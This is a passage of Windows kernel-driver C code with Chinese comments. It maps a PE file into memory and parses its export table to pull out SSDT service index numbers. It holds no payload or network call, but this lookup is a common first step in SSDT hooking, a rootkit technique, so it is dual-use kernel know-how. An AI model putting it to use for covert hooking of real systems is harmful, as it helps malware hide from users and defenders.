        KdPrint(("ZwOpenFile Error! [error code: 0x%X]", status));
        return status;
    }
    // 创建一个节对象, 以 PE 结构中的 SectionALignment 大小对齐映射文件
    status = ZwCreateSection(&hSection, SECTION_MAP_READ | SECTION_MAP_WRITE, NULL, 0, PAGE_READWRITE, 0x1000000, hFile);
    if (!NT_SUCCESS(status))
    {
        ZwClose(hFile);
        KdPrint(("ZwCreateSection Error! [error code: 0x%X]", status));
        return status;
    }
    // 映射到内存
    status = ZwMapViewOfSection(hSection, NtCurrentProcess(), &pBaseAddress, 0, 1024, 0, &viewSize, ViewShare, MEM_TOP_DOWN, PAGE_READWRITE);
    if (!NT_SUCCESS(status))
    {
        ZwClose(hSection);
        ZwClose(hFile);
        KdPrint(("ZwMapViewOfSection Error! [error code: 0x%X]", status));
        return status;
    }

    // 返回数据
    *phFile = hFile;
    *phSection = hSection;
    *ppBaseAddress = pBaseAddress;

    return status;
}

// 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
ULONG GetIndexFromExportTable(PVOID pBaseAddress, PCHAR pszFunctionName)
{
    ULONG ulFunctionIndex = 0;
    // Dos Header
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)pBaseAddress;
    // NT Header
    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((PUCHAR)pDosHeader + pDosHeader->e_lfanew);
    // Export Table
    PIMAGE_EXPORT_DIRECTORY pExportTable = (PIMAGE_EXPORT_DIRECTORY)((PUCHAR)pDosHeader + pNtHeaders->OptionalHeader.DataDirectory[0].VirtualAddress);
    // 有名称的导出函数个数
    ULONG ulNumberOfNames = pExportTable->NumberOfNames;
    // 导出函数名称地址表
    PULONG lpNameArray = (PULONG)((PUCHAR)pDosHeader + pExportTable->AddressOfNames);
    PCHAR lpName = NULL;
    // 开始遍历导出表
    for (ULONG i = 0; i < ulNumberOfNames; i++)
    {
        lpName = (PCHAR)((PUCHAR)pDosHeader + lpNameArray[i]);
        // 判断是否查找的函数
        if (0 == _strnicmp(pszFunctionName, lpName, strlen(pszFunctionName)))
        {
            // 获取导出函数地址
            USHORT uHint = *(USHORT *)((PUCHAR)pDosHeader + pExportTable->AddressOfNameOrdinals + 2 * i);
            ULONG ulFuncAddr = *(PULONG)((PUCHAR)pDosHeader + pExportTable->AddressOfFunctions + 4 * uHint);
            PVOID lpFuncAddr = (PVOID)((PUCHAR)pDosHeader + ulFuncAddr);
            // 获取 SSDT 函数 Index
#ifdef _WIN64
            ulFunctionIndex = *(ULONG *)((PUCHAR)lpFuncAddr + 4);
#else
            ulFunctionIndex = *(ULONG *)((PUCHAR)lpFuncAddr + 1);
#endif
            break;
        }
    }

    return ulFunctionIndex;
}
```
